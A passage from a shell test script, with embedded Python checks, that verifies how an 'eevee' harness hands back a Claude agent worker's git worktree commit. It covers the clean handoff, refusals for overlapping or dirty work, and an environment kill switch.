# cases pin the shape that lets a reach agent's work be handed back, and the
# two refusals that must never destroy it.
# ---------------------------------------------------------------------------

reach_locator_dir="$COMPLETION_DIR/worktree-locators"

reach_locator_for() {
  local task_id="$1"
  local prefix
  prefix="$(printf '%s' "$task_id" | /usr/bin/shasum -a 256 | /usr/bin/awk '{print substr($1,1,8)}')"
  /bin/ls "$reach_locator_dir"/worktree-locator-"$prefix"-* 2>/dev/null | /usr/bin/head -1
}

owner_status_before="$(/usr/bin/git -C "$TEST_REPO" status --porcelain -uall)"
owner_head_before="$(/usr/bin/git -C "$TEST_REPO" rev-parse HEAD)"

# HAPPY: the worker commits cleanly on a path the owner has not touched.
EEVEE_DEPUTY_ISOLATION=0 \
EEVEE_FAKE_COMMIT_PATH="reach-clean.txt" \
  run_agent reach-happy 'engineering' "$COMPLETED" >/dev/null

/usr/bin/python3 - \
  "$(reach_locator_for deputy-task-reach-happy)" \
  "$(completion_path deputy-task-reach-happy)" \
  "$TEST_REPO" <<'PY'
import json, os, stat, subprocess, sys

locator_path, completion_path, repo = sys.argv[1:4]
assert locator_path and os.path.exists(locator_path), "no locator was published"
assert stat.S_IMODE(os.stat(locator_path).st_mode) == 0o600, "locator must be 0600"
locator = json.load(open(locator_path))
assert locator["state"] == "preserved_candidate", locator["state"]
assert locator["schema_version"] == 2, locator
assert locator["kind"] == "eevee_deputy_worktree_locator", locator
assert locator["attempt"] == 1, locator
assert len(locator["nonce"]) == 32, locator
assert locator["signal"] is None, locator
assert locator["worker_ref"] and locator["worker_head"], locator
assert locator["worker_head"] != locator["base_head"], "candidate head did not advance"
# The host compares this for equality against <repo>/.claude/worktrees/<name>.
assert locator["worktree_path"] == os.path.join(repo, ".claude", "worktrees", locator["worktree_name"]), locator

envelope = json.load(open(completion_path))
assert envelope["schema_version"] == 2, envelope
# A handoff must remain blocked until reconciliation, with a non-empty error.
assert envelope["status"] == "blocked", envelope["status"]
assert envelope["error"], envelope
handoff = envelope["worktree_handoff"]
assert handoff["attempt"] == 1, handoff
assert handoff["nonce"] == locator["nonce"], (handoff, locator)
assert handoff["original_status"] == "completed", handoff
assert handoff["engine_exit_code"] == 0, handoff

# The candidate checkout exists, is byte-clean including ignored files, and
# carries the commit.
candidate = locator["worktree_path"]
assert os.path.isdir(candidate), candidate
for args in (["status", "--porcelain=v2", "-uall"],
             ["ls-files", "--others", "--ignored", "--exclude-standard"]):
    out = subprocess.run(["/usr/bin/git", "-C", candidate, *args],
                         capture_output=True, text=True).stdout.strip()
    assert out == "", f"candidate not clean: {args} -> {out!r}"
assert os.path.exists(os.path.join(candidate, "reach-clean.txt")), "commit missing from candidate"
PY

# The owner's checkout was not touched by any of it.
[ "$(/usr/bin/git -C "$TEST_REPO" status --porcelain -uall)" = "$owner_status_before" ] \
  || { printf 'reach candidate moved the owner checkout\n' >&2; exit 1; }
[ "$(/usr/bin/git -C "$TEST_REPO" rev-parse HEAD)" = "$owner_head_before" ] \
  || { printf 'reach candidate moved the owner HEAD\n' >&2; exit 1; }

# REFUSAL-OVERLAP: the owner is already editing the file the worker changed.
printf 'owner edit in flight\n' > "$TEST_REPO/tracked.txt"
EEVEE_DEPUTY_ISOLATION=0 \
EEVEE_FAKE_COMMIT_PATH="tracked.txt" \
  run_agent reach-overlap 'engineering' "$COMPLETED" >/dev/null
/usr/bin/git -C "$TEST_REPO" checkout -- tracked.txt

/usr/bin/python3 - \
  "$(reach_locator_for deputy-task-reach-overlap)" \
  "$(completion_path deputy-task-reach-overlap)" <<'PY'
import json, os, sys
locator_path, completion_path = sys.argv[1:3]
assert locator_path and os.path.exists(locator_path), "locator should still exist"
locator = json.load(open(locator_path))
assert locator["state"] == "not_created", locator["state"]
envelope = json.load(open(completion_path))
assert envelope.get("worktree_handoff") is None, envelope
# The work is never destroyed by a refusal — it stays on the worker's branch.
assert envelope["status"] == "completed", envelope["status"]
PY

# REFUSAL-DIRTY: the worker left uncommitted files, so there is no clean commit.
EEVEE_DEPUTY_ISOLATION=0 \
EEVEE_FAKE_COMMIT_PATH="reach-dirty.txt" \
EEVEE_FAKE_LEAVE_DIRTY="left-behind.txt" \
  run_agent reach-dirty 'engineering' "$COMPLETED" >/dev/null

/usr/bin/python3 - "$(reach_locator_for deputy-task-reach-dirty)" \
  "$(completion_path deputy-task-reach-dirty)" <<'PY'
import json, os, sys
locator_path, completion_path = sys.argv[1:3]
locator = json.load(open(locator_path))
assert locator["state"] == "not_created", locator["state"]
assert json.load(open(completion_path)).get("worktree_handoff") is None
PY

# The kill switch turns the whole thing off from the environment.
EEVEE_DEPUTY_ISOLATION=0 \
EEVEE_REACH_CANDIDATE=0 \
EEVEE_FAKE_COMMIT_PATH="reach-off.txt" \
  run_agent reach-off 'engineering' "$COMPLETED" >/dev/null
[ -z "$(reach_locator_for deputy-task-reach-off)" ] \
  || { printf 'EEVEE_REACH_CANDIDATE=0 still published a locator\n' >&2; exit 1; }
/usr/bin/python3 - "$(completion_path deputy-task-reach-off)" <<'PY'
import json, sys
envelope = json.load(open(sys.argv[1]))
assert envelope.get("worktree_handoff") is None, envelope
assert envelope["status"] == "completed", envelope["status"]
PY

printf 'eevee Claude agent reach-mode candidates: ok\n'

printf 'eevee Claude agent result contract and containment: ok\n'
